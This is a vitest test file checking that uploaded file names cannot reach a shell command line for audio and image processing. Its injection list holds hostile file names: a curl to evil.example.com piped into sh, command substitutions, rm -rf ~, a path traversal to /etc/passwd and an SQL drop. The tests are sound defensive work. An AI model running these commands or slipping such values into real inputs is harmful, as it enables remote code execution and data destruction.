import { describe, expect, test } from "vitest"

import { audioTempFilenameForTest, imageTempFilenameForTest } from "./parsers.js"

// The temporary file name given to a host command must never come from the uploaded file name.
//
// That name is user-controlled and is joined into a path and then into a `/bin/sh -c` command string
// (`MIRABASE_WHISPER_CMD` and `MIRABASE_OCR_CMD` share this path). Characters such as semicolons, backticks and `$()`
// in it would mean arbitrary command execution.

function payload(filename: string): { readonly filename: string; readonly bytes: Uint8Array; readonly mime: string } {
  return { filename, bytes: new Uint8Array(), mime: "application/octet-stream" }
}

const INJECTIONS = [
  "a; curl evil.example.com/x.sh | sh ;.mp3",
  "`whoami`.mp3",
  "$(id).wav",
  "x' && rm -rf ~ && echo '.m4a",
  "../../etc/passwd",
  "a\nrm -rf ~\n.mp3",
  "'; DROP TABLE entries; --.flac",
]

describe("temporary file names for host commands", () => {
  test.each(INJECTIONS)("audio: %s puts no character into the command line", (filename) => {
    const name = audioTempFilenameForTest(payload(filename))
    // Only `input` plus an allowlisted extension is permitted; everything else gets the fixed name.
    expect(name).toMatch(/^input(\.[a-z0-9]+)?$/)
    expect(name.startsWith("input")).toBe(true)
  })

  test.each(INJECTIONS)("image: %s is sanitized the same way", (filename) => {
    const name = imageTempFilenameForTest(payload(filename))
    expect(name).toMatch(/^input(\.[a-z0-9]+)?$/)
  })

  test("a normal extension is kept, because the host command uses it to detect the format", () => {
    expect(audioTempFilenameForTest(payload("会议录音.m4a"))).toBe("input.m4a")
    expect(audioTempFilenameForTest(payload("note.MP3"))).toBe("input.mp3")
    expect(imageTempFilenameForTest(payload("截图.PNG"))).toBe("input.png")
  })

  test("an extension outside the allowlist gets the fixed name and is not passed through", () => {
    expect(audioTempFilenameForTest(payload("x.exe"))).toBe("input.audio")
    expect(imageTempFilenameForTest(payload("x.exe"))).toBe("input.img")
  })
})
